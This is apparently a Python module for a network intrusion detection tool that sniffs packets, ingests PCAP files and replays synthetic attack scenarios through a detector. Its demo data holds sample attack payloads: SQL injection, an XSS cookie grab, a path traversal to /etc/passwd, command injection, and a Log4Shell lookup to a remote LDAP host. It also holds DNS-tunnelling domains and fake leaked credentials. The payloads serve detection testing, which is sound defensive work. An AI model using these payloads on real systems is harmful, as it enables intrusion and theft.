"""
AetherScope: Network Packet Sniffer & Deep Packet Ingestion Pipeline
====================================================================
Multi-threaded live packet ingestion pipeline plus offline PCAP/PCAPNG
ingestion and synthetic multi-layer demo replay:
1. Sniffer Thread: Scapy background capture extracting Layer 3/4 headers
   and Layer 7 application payloads (DNS queries, HTTP text, Raw bytes).
2. Packet Queue: Thread-safe queue.Queue buffering parsed frames.
3. Pipeline Worker Thread: Consumes queue, triggers dynamic anomaly
   and DPI detection engines, flushes batches to SQLite, prunes old data,
   and updates metrics.
4. Offline Ingestion (`ingest_pcap`) & Demo Replay (`run_demo_replay`):
   Allows full NIDS/DPI execution without root or raw sockets.
"""

import logging
import queue
import threading
import time
from pathlib import Path
from typing import Any, Callable, Dict, Iterable, List, Optional, Tuple, Union

try:
    from scapy.all import (  # type: ignore[attr-defined]
        ARP,
        DNS,
        DNSQR,
        ICMP,
        IP,
        TCP,
        UDP,
        IPv6,
        PcapReader,
        Raw,
        conf,
        get_if_list,
        sniff,
    )

    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

from aetherscope.config import AetherScopeConfig, config
from aetherscope.database import DatabaseManager
from aetherscope.detector import AnomalyDetector

logger = logging.getLogger("AetherScope.Sniffer")

VALID_DEMO_SCENARIOS = (
    "all",
    "normal",
    "warmup",
    "port_scan",
    "syn_flood",
    "arp_spoofing",
    "icmp_flood",
    "dns_tunneling",
    "web_exploits",
    "cred_leak",
    "volume_spike",
)


def _resolve_ip_proto(proto_num: int) -> str:
    """Translates IP protocol numbers to common names."""
    mapping = {1: "ICMP", 6: "TCP", 17: "UDP", 2: "IGMP", 47: "GRE", 50: "ESP"}
    return mapping.get(proto_num, f"IP-{proto_num}")


def parse_scapy_packet(
    pkt: Any,
    max_payload_bytes: Optional[int] = None,
    store_payload: bool = True,
) -> Optional[Dict[str, Any]]:
    """Extracts Layer 3/4 network headers and Layer 7 application payloads from a Scapy packet."""
    if not SCAPY_AVAILABLE:
        return None

    inspect_limit = (
        max_payload_bytes
        if max_payload_bytes is not None
        else config.dpi.max_payload_inspect_bytes
    )

    try:
        timestamp = float(pkt.time) if hasattr(pkt, "time") else time.time()
        pkt_len = len(pkt)
        src_ip = "0.0.0.0"
        dst_ip = "0.0.0.0"
        protocol = "OTHER"
        src_port: Optional[int] = None
        dst_port: Optional[int] = None
        tcp_flags = ""
        dns_query: Optional[str] = None
        dns_qtype: Optional[int] = None
        payload_text = ""

        # Layer 3: IP / IPv6 / ARP
        if pkt.haslayer(IP):
            src_ip = str(pkt[IP].src)
            dst_ip = str(pkt[IP].dst)
            proto_num = int(pkt[IP].proto)
            protocol = _resolve_ip_proto(proto_num)
        elif pkt.haslayer(IPv6):
            src_ip = str(pkt[IPv6].src)
            dst_ip = str(pkt[IPv6].dst)
            protocol = "IPv6"
        elif pkt.haslayer(ARP):
            src_ip = str(pkt[ARP].psrc)
            dst_ip = str(pkt[ARP].pdst)
            src_mac = (
                str(pkt[ARP].hwsrc).lower() if hasattr(pkt[ARP], "hwsrc") else None
            )
            return {
                "timestamp": timestamp,
                "src_ip": src_ip,
                "dst_ip": dst_ip,
                "protocol": "ARP",
                "src_port": None,
                "dst_port": None,
                "src_mac": src_mac,
                "length": pkt_len,
                "tcp_flags": "",
                "dns_query": None,
                "dns_qtype": None,
                "payload_text": "",
            }
        else:
            return None  # Ignore non-routable link-layer frames

        # Layer 4: TCP / UDP / ICMP
        if pkt.haslayer(TCP):
            protocol = "TCP"
            src_port = int(pkt[TCP].sport)
            dst_port = int(pkt[TCP].dport)
            tcp_flags = str(pkt[TCP].flags)
        elif pkt.haslayer(UDP):
            protocol = "UDP"
            src_port = int(pkt[UDP].sport)
            dst_port = int(pkt[UDP].dport)
        elif pkt.haslayer(ICMP):
            protocol = "ICMP"

        # Layer 7: DNS Query Extraction
        if pkt.haslayer(DNS) and pkt.haslayer(DNSQR):
            try:
                qname = pkt[DNSQR].qname
                if isinstance(qname, bytes):
                    dns_query = qname.decode("utf-8", errors="ignore").rstrip(".")
                else:
                    dns_query = str(qname).rstrip(".")
                dns_qtype = int(pkt[DNSQR].qtype)
            except Exception:
                pass

        # Layer 7: Raw Application Payload Extraction (HTTP / Exploit text)
        if store_payload and pkt.haslayer(Raw):
            try:
                raw_bytes = pkt[Raw].load[:inspect_limit]
                payload_text = raw_bytes.decode("utf-8", errors="ignore")
            except Exception:
                pass

        return {
            "timestamp": timestamp,
            "src_ip": src_ip,
            "dst_ip": dst_ip,
            "protocol": protocol,
            "src_port": src_port,
            "dst_port": dst_port,
            "length": pkt_len,
            "tcp_flags": tcp_flags,
            "dns_query": dns_query,
            "dns_qtype": dns_qtype,
            "payload_text": payload_text,
        }
    except Exception as exc:
        logger.debug(f"Packet parsing error: {exc}")
        return None


def _ingest_parsed_packets(
    packets: Iterable[Dict[str, Any]],
    detector: AnomalyDetector,
    db: DatabaseManager,
    progress_callback: Optional[Callable[[int, int], None]] = None,
    batch_size: Optional[int] = None,
) -> Tuple[int, int, Dict[str, int], Optional[float]]:
    """
    Shared ingestion loop for offline PCAP replay and synthetic demo scenarios.
    Feeds parsed packet dicts through the detector, persists packets/alerts/metrics,
    and returns (packets_ingested, alerts_generated, alert_type_counts, last_ts).
    """
    flush_size = batch_size or config.db.batch_insert_size
    packet_batch: List[Dict[str, Any]] = []
    alert_batch: List[Dict[str, Any]] = []
    alert_type_counts: Dict[str, int] = {}

    packets_ingested = 0
    alerts_generated = 0
    last_ts: Optional[float] = None

    bucket_start: Optional[float] = None
    bucket_pkts = 0
    bucket_bytes = 0
    bucket_syns = 0
    bucket_acks = 0

    for pkt in packets:
        pkt_ts = float(pkt.get("timestamp", time.time()))
        last_ts = pkt_ts
        packets_ingested += 1
        packet_batch.append(pkt)

        if bucket_start is None:
            bucket_start = pkt_ts

        bucket_pkts += 1
        bucket_bytes += int(pkt.get("length", 0) or 0)
        flags = str(pkt.get("tcp_flags", "") or "")
        if "S" in flags and "A" not in flags:
            bucket_syns += 1
        if "A" in flags:
            bucket_acks += 1

        if (pkt_ts - bucket_start) >= 1.0:
            elapsed = max(pkt_ts - bucket_start, 1.0)
            bandwidth_kbps = (bucket_bytes * 8.0) / (elapsed * 1000.0)
            db.insert_metric(
                {
                    "timestamp": pkt_ts,
                    "packet_count": bucket_pkts,
                    "byte_count": bucket_bytes,
                    "bandwidth_kbps": round(bandwidth_kbps, 2),
                    "syn_count": bucket_syns,
                    "ack_count": bucket_acks,
                }
            )
            bucket_start = pkt_ts
            bucket_pkts = 0
            bucket_bytes = 0
            bucket_syns = 0
            bucket_acks = 0

        alerts = detector.process_packet(pkt)
        if alerts:
            alerts_generated += len(alerts)
            alert_batch.extend(alerts)
            for alert in alerts:
                a_type = str(alert.get("alert_type", "UNKNOWN"))
                alert_type_counts[a_type] = alert_type_counts.get(a_type, 0) + 1

        if len(packet_batch) >= flush_size:
            db.bulk_insert_packets(packet_batch)
            packet_batch.clear()
            if alert_batch:
                db.bulk_insert_anomalies(alert_batch)
                alert_batch.clear()
            if progress_callback is not None:
                progress_callback(packets_ingested, alerts_generated)

    if packet_batch:
        db.bulk_insert_packets(packet_batch)
        packet_batch.clear()

    if alert_batch:
        db.bulk_insert_anomalies(alert_batch)
        alert_batch.clear()

    if bucket_pkts > 0 and last_ts is not None:
        elapsed = max((last_ts - (bucket_start or last_ts)), 1.0)
        bandwidth_kbps = (bucket_bytes * 8.0) / (elapsed * 1000.0)
        db.insert_metric(
            {
                "timestamp": last_ts,
                "packet_count": bucket_pkts,
                "byte_count": bucket_bytes,
                "bandwidth_kbps": round(bandwidth_kbps, 2),
                "syn_count": bucket_syns,
                "ack_count": bucket_acks,
            }
        )

    if progress_callback is not None:
        progress_callback(packets_ingested, alerts_generated)

    return packets_ingested, alerts_generated, alert_type_counts, last_ts


def ingest_pcap(
    file_path: Union[str, Path],
    detector: AnomalyDetector,
    db: DatabaseManager,
    progress_callback: Optional[Callable[[int, int], None]] = None,
) -> Dict[str, Any]:
    """
    Offline PCAP / PCAPNG ingestion using Scapy PcapReader without root privileges.
    Parses packets, evaluates anomaly & DPI detection rules, and persists telemetry.
    """
    if not SCAPY_AVAILABLE:
        raise RuntimeError("Scapy is required for offline PCAP ingestion.")

    path = Path(file_path)
    if not path.is_file():
        raise FileNotFoundError(f"PCAP file not found: {path}")

    started = time.perf_counter()
    packets_read = 0

    def _iter_pcap_packets() -> Iterable[Dict[str, Any]]:
        nonlocal packets_read
        with PcapReader(str(path)) as reader:
            for raw_pkt in reader:
                packets_read += 1
                parsed = parse_scapy_packet(
                    raw_pkt,
                    max_payload_bytes=detector.dpi_cfg.max_payload_inspect_bytes,
                    store_payload=config.sniffer.store_payload,
                )
                if parsed is not None:
                    yield parsed

    ingested, alerts_count, alert_types, _ = _ingest_parsed_packets(
        _iter_pcap_packets(),
        detector=detector,
        db=db,
        progress_callback=progress_callback,
    )

    elapsed = time.perf_counter() - started
    logger.info(
        f"Ingested PCAP '{path.name}': {ingested}/{packets_read} packets, "
        f"{alerts_count} alerts in {elapsed:.2f}s"
    )
    return {
        "file_path": str(path),
        "packets_read": packets_read,
        "packets_ingested": ingested,
        "alerts_generated": alerts_count,
        "alert_types": alert_types,
        "duration_seconds": round(elapsed, 3),
    }


def _build_normal_packets(start_ts: float, count: int = 120, dt: float = 0.3) -> List[Dict[str, Any]]:
    """Generates normal background HTTP, HTTPS, DNS, and ICMP traffic."""
    sources = ["192.168.1.10", "192.168.1.15", "192.168.1.22", "192.168.1.45"]
    domains = ["google.com", "github.com", "cloudflare.com", "python.org"]
    packets: List[Dict[str, Any]] = []
    ts = start_ts

    for i in range(count):
        src_ip = sources[i % len(sources)]
        kind = i % 4
        if kind == 0:
            sport = 40000 + (i % 5000)
            packets.append(
                {
                    "timestamp": ts,
                    "src_ip": src_ip,
                    "dst_ip": "192.168.1.1",
                    "protocol": "TCP",
                    "src_port": sport,
                    "dst_port": 80,
                    "length": 64,
                    "tcp_flags": "S",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
            packets.append(
                {
                    "timestamp": ts + 0.01,
                    "src_ip": src_ip,
                    "dst_ip": "192.168.1.1",
                    "protocol": "TCP",
                    "src_port": sport,
                    "dst_port": 80,
                    "length": 180,
                    "tcp_flags": "PA",
                    "dns_query": None,
                    "payload_text": "GET /index.html HTTP/1.1\r\nHost: internal.local\r\n\r\n",
                }
            )
        elif kind == 1:
            sport = 45000 + (i % 5000)
            packets.append(
                {
                    "timestamp": ts,
                    "src_ip": src_ip,
                    "dst_ip": "192.168.1.1",
                    "protocol": "TCP",
                    "src_port": sport,
                    "dst_port": 443,
                    "length": 64,
                    "tcp_flags": "S",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
            packets.append(
                {
                    "timestamp": ts + 0.01,
                    "src_ip": src_ip,
                    "dst_ip": "192.168.1.1",
                    "protocol": "TCP",
                    "src_port": sport,
                    "dst_port": 443,
                    "length": 140,
                    "tcp_flags": "A",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
        elif kind == 2:
            packets.append(
                {
                    "timestamp": ts,
                    "src_ip": src_ip,
                    "dst_ip": "8.8.8.8",
                    "protocol": "UDP",
                    "src_port": 51000 + i,
                    "dst_port": 53,
                    "length": 78,
                    "tcp_flags": "",
                    "dns_query": domains[i % len(domains)],
                    "payload_text": "",
                }
            )
        else:
            packets.append(
                {
                    "timestamp": ts,
                    "src_ip": src_ip,
                    "dst_ip": "192.168.1.1",
                    "protocol": "ICMP",
                    "src_port": None,
                    "dst_port": None,
                    "length": 84,
                    "tcp_flags": "",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
        ts += dt
    return packets


def _build_demo_scenario_packets(scenario: str, base_ts: float) -> List[Dict[str, Any]]:
    """Builds synthetic multi-layer packet dictionaries for a requested demo scenario."""
    packets: List[Dict[str, Any]] = []
    ts = base_ts

    if scenario in ("all", "normal", "warmup"):
        normal_pkts = _build_normal_packets(ts, count=120, dt=0.3)
        packets.extend(normal_pkts)
        ts = normal_pkts[-1]["timestamp"] + 2.0

    if scenario in ("all", "port_scan"):
        ports = [
            21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445,
            993, 995, 1433, 1521, 3306, 3389, 5432, 5900, 6379, 8000,
            8080, 8443, 9000,
        ]
        for idx, port in enumerate(ports):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.08),
                    "src_ip": "10.0.0.77",
                    "dst_ip": "192.168.1.10",
                    "protocol": "TCP",
                    "src_port": 52000 + idx,
                    "dst_port": port,
                    "length": 60,
                    "tcp_flags": "S",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
        ts += len(ports) * 0.08 + 2.0

    if scenario in ("all", "syn_flood"):
        for idx in range(80):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.02),
                    "src_ip": "192.168.1.250",
                    "dst_ip": "192.168.1.10",
                    "protocol": "TCP",
                    "src_port": 30000 + idx,
                    "dst_port": 80,
                    "length": 60,
                    "tcp_flags": "S",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
        ts += 80 * 0.02 + 2.0

    if scenario in ("all", "arp_spoofing"):
        packets.append(
            {
                "timestamp": ts,
                "src_ip": "192.168.1.1",
                "dst_ip": "192.168.1.255",
                "protocol": "ARP",
                "src_port": None,
                "dst_port": None,
                "src_mac": "00:11:22:33:44:55",
                "length": 42,
                "tcp_flags": "",
                "dns_query": None,
                "payload_text": "",
            }
        )
        packets.append(
            {
                "timestamp": ts + 0.5,
                "src_ip": "192.168.1.1",
                "dst_ip": "192.168.1.255",
                "protocol": "ARP",
                "src_port": None,
                "dst_port": None,
                "src_mac": "aa:bb:cc:dd:ee:ff",
                "length": 42,
                "tcp_flags": "",
                "dns_query": None,
                "payload_text": "",
            }
        )
        ts += 2.0

    if scenario in ("all", "icmp_flood"):
        for idx in range(35):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.05),
                    "src_ip": "10.0.0.210",
                    "dst_ip": "192.168.1.10",
                    "protocol": "ICMP",
                    "src_port": None,
                    "dst_port": None,
                    "length": 98,
                    "tcp_flags": "",
                    "dns_query": None,
                    "payload_text": "",
                }
            )
        ts += 35 * 0.05 + 2.0

    if scenario in ("all", "dns_tunneling"):
        tunnel_queries = [
            "a8f3b9c0192e48b1104e7a889b.tunnel.exfil-c2.net",
            "mzxw6ytboi5gi3tpnbswy3dpeb3w64tmmq.exfil.darkops.io",
            "k9x2m7p4q1w8z3v6n5b0c2f4h7j9l1r3t5.ns1.botnet-dns.xyz",
            "9f8e7d6c5b4a39281726354453627180ab.c2-channel.org",
        ]
        for idx in range(12):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.2),
                    "src_ip": "192.168.1.188",
                    "dst_ip": "8.8.8.8",
                    "protocol": "UDP",
                    "src_port": 54000 + idx,
                    "dst_port": 53,
                    "length": 132,
                    "tcp_flags": "",
                    "dns_query": tunnel_queries[idx % len(tunnel_queries)],
                    "payload_text": "",
                }
            )
        ts += 12 * 0.2 + 2.0

    if scenario in ("all", "web_exploits"):
        exploits = [
            "GET /login.php?user=admin' OR '1'='1 HTTP/1.1\r\nHost: target.local\r\n\r\n",
            "GET /search?q=%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1\r\nHost: target.local\r\n\r\n",
            "GET /comment?text=<script>alert(document.cookie)</script> HTTP/1.1\r\nHost: target.local\r\n\r\n",
            "GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: target.local\r\n\r\n",
            "POST /api/ping HTTP/1.1\r\nHost: target.local\r\n\r\nip=127.0.0.1; whoami",
            "GET /login HTTP/1.1\r\nHost: target.local\r\nUser-Agent: ${jndi:ldap://192.168.1.50:1389/Exploit}\r\n\r\n",
        ]
        for idx, payload in enumerate(exploits):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.4),
                    "src_ip": "10.0.0.133",
                    "dst_ip": "192.168.1.10",
                    "protocol": "TCP",
                    "src_port": 44000 + idx,
                    "dst_port": 80,
                    "length": 240,
                    "tcp_flags": "PA",
                    "dns_query": None,
                    "payload_text": payload,
                }
            )
        ts += len(exploits) * 0.4 + 2.0

    if scenario in ("all", "cred_leak"):
        leaks = [
            "POST /api/auth HTTP/1.1\r\nHost: api.service.local\r\n\r\nusername=admin&password=SuperSecretPassword123!",
            "GET /query?api_key=sk_live_994810293847561029384 HTTP/1.1\r\nHost: api.service.local\r\n\r\n",
            "GET /admin HTTP/1.1\r\nHost: target.local\r\nAuthorization: Basic YWRtaW46YWRtaW4xMjM0NQ==\r\n\r\n",
            "GET /profile HTTP/1.1\r\nAuthorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.signature123\r\n\r\n",
        ]
        for idx, payload in enumerate(leaks):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.4),
                    "src_ip": "192.168.1.75",
                    "dst_ip": "192.168.1.10",
                    "protocol": "TCP",
                    "src_port": 46000 + idx,
                    "dst_port": 80,
                    "length": 220,
                    "tcp_flags": "PA",
                    "dns_query": None,
                    "payload_text": payload,
                }
            )
        ts += len(leaks) * 0.4 + 2.0

    if scenario in ("all", "volume_spike"):
        if scenario == "volume_spike":
            # Seed a low-rate baseline window before the surge when run standalone
            seed_pkts = _build_normal_packets(ts, count=12, dt=0.25)
            packets.extend(seed_pkts)
            ts = seed_pkts[-1]["timestamp"] + 0.5

        for idx in range(250):
            packets.append(
                {
                    "timestamp": ts + (idx * 0.01),
                    "src_ip": "172.16.5.88",
                    "dst_ip": "192.168.1.10",
                    "protocol": "UDP",
                    "src_port": 25000 + (idx % 1000),
                    "dst_port": 9999,
                    "length": 1200,
                    "tcp_flags": "",
                    "dns_query": None,
                    "payload_text": "",
                }
            )

    return packets


def run_demo_replay(
    detector: AnomalyDetector,
    db: DatabaseManager,
    scenario: str = "all",
    progress_callback: Optional[Callable[[int, int], None]] = None,
) -> Dict[str, Any]:
    """
    Runs a pure-Python synthetic traffic and multi-layer attack replay directly
    through the detector and database without requiring root or raw sockets.
    """
    normalized = scenario.lower().strip()
    if normalized not in VALID_DEMO_SCENARIOS:
        raise ValueError(
            f"Unknown demo scenario '{scenario}'. Valid options: {', '.join(VALID_DEMO_SCENARIOS)}"
        )

    started = time.perf_counter()
    now = time.time()
    raw_packets = _build_demo_scenario_packets(normalized, base_ts=0.0)
    if raw_packets:
        max_rel_ts = max(float(p["timestamp"]) for p in raw_packets)
        offset = now - max_rel_ts - 1.0
        for pkt in raw_packets:
            pkt["timestamp"] = float(pkt["timestamp"]) + offset

    ingested, alerts_count, alert_types, last_ts = _ingest_parsed_packets(
        raw_packets,
        detector=detector,
        db=db,
        progress_callback=progress_callback,
    )

    elapsed = time.perf_counter() - started
    baseline_state = detector.get_baseline_status(now=last_ts)["state"]
    logger.info(
        f"Demo replay '{normalized}' completed: {ingested} packets, "
        f"{alerts_count} alerts in {elapsed:.2f}s"
    )
    return {
        "scenario": normalized,
        "packets_ingested": ingested,
        "alerts_generated": alerts_count,
        "alert_types": alert_types,
        "baseline_state": baseline_state,
        "duration_seconds": round(elapsed, 3),
    }


class PacketPipeline:
    """
    Orchestrates live Scapy packet sniffing, thread-safe queuing,
    dynamic statistical anomaly detection, Layer 7 DPI inspection,
    and batched database writes.
    """

    def __init__(
        self,
        detector: Optional[AnomalyDetector] = None,
        db: Optional[DatabaseManager] = None,
        app_config: Optional[AetherScopeConfig] = None,
    ) -> None:
        self.config: AetherScopeConfig = app_config or config
        self.detector: AnomalyDetector = detector or AnomalyDetector()
        self.db: DatabaseManager = db or DatabaseManager()
        self.packet_queue: queue.Queue[Dict[str, Any]] = queue.Queue(
            maxsize=self.config.sniffer.packet_queue_maxsize
        )
        self.stop_event = threading.Event()
        self.sniffer_thread: Optional[threading.Thread] = None
        self.worker_thread: Optional[threading.Thread] = None
        self.is_active: bool = False

        # Live counters
        self.total_captured: int = 0
        self.total_dropped: int = 0
        self.alerts_generated: int = 0
        self.active_interface: Optional[str] = None

    # =========================================================================
    # Header Extraction & Deep Packet Ingestion
    # =========================================================================

    def _parse_packet(self, pkt: Any) -> Optional[Dict[str, Any]]:
        """Extracts Layer 3/4 network headers and Layer 7 application payloads."""
        return parse_scapy_packet(
            pkt,
            max_payload_bytes=self.config.dpi.max_payload_inspect_bytes,
            store_payload=self.config.sniffer.store_payload,
        )

    @staticmethod
    def _resolve_ip_proto(proto_num: int) -> str:
        """Translates IP protocol numbers to common names."""
        return _resolve_ip_proto(proto_num)

    # =========================================================================
    # Sniffer Execution Loop
    # =========================================================================

    def _packet_callback(self, pkt: Any) -> None:
        """Callback invoked by Scapy for every captured network packet."""
        parsed = self._parse_packet(pkt)
        if not parsed:
            return

        self.total_captured += 1
        try:
            self.packet_queue.put_nowait(parsed)
        except queue.Full:
            self.total_dropped += 1
            logger.warning("Packet queue full! Dropping frame.")

    def _sniff_worker(self, interface: Optional[str], bpf_filter: Optional[str]) -> None:
        """Dedicated thread executing the Scapy sniff loop."""
        logger.info(f"Sniffer thread started on interface: {interface or 'DEFAULT'}")
        conf.sniff_promisc = self.config.sniffer.promiscuous

        try:
            sniff(
                iface=interface,
                filter=bpf_filter,
                prn=self._packet_callback,
                store=False,
                stop_filter=lambda _: self.stop_event.is_set(),
            )
        except Exception as e:
            logger.error(f"Fatal error in sniffer loop: {e}", exc_info=True)
        finally:
            logger.info("Sniffer capture loop terminated.")

    # =========================================================================
    # Pipeline Processing & DB Ingestion Worker
    # =========================================================================

    def _pipeline_worker(self) -> None:
        """
        Background worker consuming from the packet queue:
        - Runs dynamic statistical anomaly & DPI detection on each packet
        - Batches packets for bulk DB commit
        - Periodically aggregates traffic metrics and prunes old retention data
        """
        logger.info("Pipeline processing worker started.")
        packet_batch: List[Dict[str, Any]] = []
        last_flush_time = time.time()
        last_metric_time = time.time()
        last_prune_time = time.time()
        prune_interval_seconds = 300.0

        # Rolling metric accumulators
        metric_packets = 0
        metric_bytes = 0
        metric_syns = 0
        metric_acks = 0

        while not self.stop_event.is_set() or not self.packet_queue.empty():
            try:
                # Wait up to 200ms for a packet
                packet = self.packet_queue.get(timeout=0.2)
                packet_batch.append(packet)

                # Update metric counters
                metric_packets += 1
                metric_bytes += int(packet.get("length", 0) or 0)
                flags = str(packet.get("tcp_flags", "") or "")
                if "S" in flags and "A" not in flags:
                    metric_syns += 1
                if "A" in flags:
                    metric_acks += 1

                # 1. Anomaly Detection & DPI Trigger
                alerts = self.detector.process_packet(packet)
                if alerts:
                    self.alerts_generated += len(alerts)
                    self.db.bulk_insert_anomalies(alerts)

                self.packet_queue.task_done()
            except queue.Empty:
                pass

            now = time.time()

            # 2. Database Packet Batch Flush
            time_to_flush = (now - last_flush_time) >= self.config.db.flush_interval_seconds
            size_to_flush = len(packet_batch) >= self.config.db.batch_insert_size

            if (time_to_flush or size_to_flush) and packet_batch:
                try:
                    self.db.bulk_insert_packets(packet_batch)
                except Exception as e:
                    logger.error(f"Error persisting packet batch: {e}")
                packet_batch.clear()
                last_flush_time = now

            # 3. Periodic Traffic Metric Snapshot (every 1s)
            if (now - last_metric_time) >= 1.0:
                elapsed = now - last_metric_time
                bandwidth_kbps = (metric_bytes * 8.0) / (elapsed * 1000.0)
                try:
                    self.db.insert_metric(
                        {
                            "timestamp": now,
                            "packet_count": metric_packets,
                            "byte_count": metric_bytes,
                            "bandwidth_kbps": round(bandwidth_kbps, 2),
                            "syn_count": metric_syns,
                            "ack_count": metric_acks,
                        }
                    )
                except Exception as e:
                    logger.error(f"Error recording metric: {e}")

                # Reset metric interval accumulators
                metric_packets = 0
                metric_bytes = 0
                metric_syns = 0
                metric_acks = 0
                last_metric_time = now

            # 4. Periodic DB Retention Pruning
            if (now - last_prune_time) >= prune_interval_seconds:
                try:
                    retention_seconds = self.config.db.retention_period_hours * 3600
                    self.db.prune_old_data(retention_seconds)
                except Exception as e:
                    logger.error(f"Error pruning old database records: {e}")
                last_prune_time = now

        # Flush any remaining packets on shutdown
        if packet_batch:
            try:
                self.db.bulk_insert_packets(packet_batch)
            except Exception as e:
                logger.error(f"Error during final packet flush: {e}")
            packet_batch.clear()

        logger.info("Pipeline worker shut down cleanly.")

    # =========================================================================
    # Lifecycle Management
    # =========================================================================

    def start(
        self,
        interface: Optional[str] = None,
        bpf_filter: Optional[str] = None,
    ) -> bool:
        """Starts both the Scapy sniffer and the pipeline worker threads."""
        if self.is_active:
            logger.warning("Pipeline is already running.")
            return True

        if not SCAPY_AVAILABLE:
            logger.error("Scapy is not installed. Sniffing cannot start.")
            return False

        self.stop_event.clear()
        self.active_interface = interface or self.config.sniffer.interface
        bpf = bpf_filter or self.config.sniffer.bpf_filter

        self.worker_thread = threading.Thread(
            target=self._pipeline_worker,
            name="AetherScope-PipelineWorker",
            daemon=True,
        )
        self.worker_thread.start()

        self.sniffer_thread = threading.Thread(
            target=self._sniff_worker,
            args=(self.active_interface, bpf),
            name="AetherScope-Sniffer",
            daemon=True,
        )
        self.sniffer_thread.start()

        self.is_active = True
        logger.info("AetherScope packet capture and analysis pipeline ACTIVE.")
        return True

    def stop(self) -> None:
        """Gracefully halts capture and pipeline workers."""
        if not self.is_active:
            return

        logger.info("Initiating graceful shutdown of AetherScope pipeline...")
        self.stop_event.set()

        if self.sniffer_thread and self.sniffer_thread.is_alive():
            self.sniffer_thread.join(timeout=2.0)

        if self.worker_thread and self.worker_thread.is_alive():
            self.worker_thread.join(timeout=3.0)

        self.is_active = False
        logger.info("AetherScope pipeline successfully stopped.")

    @staticmethod
    def get_available_interfaces() -> List[str]:
        """Discovers list of network interfaces available on the system."""
        if not SCAPY_AVAILABLE:
            return []
        try:
            return list(get_if_list())
        except Exception as e:
            logger.warning(f"Unable to retrieve interfaces: {e}")
            return []
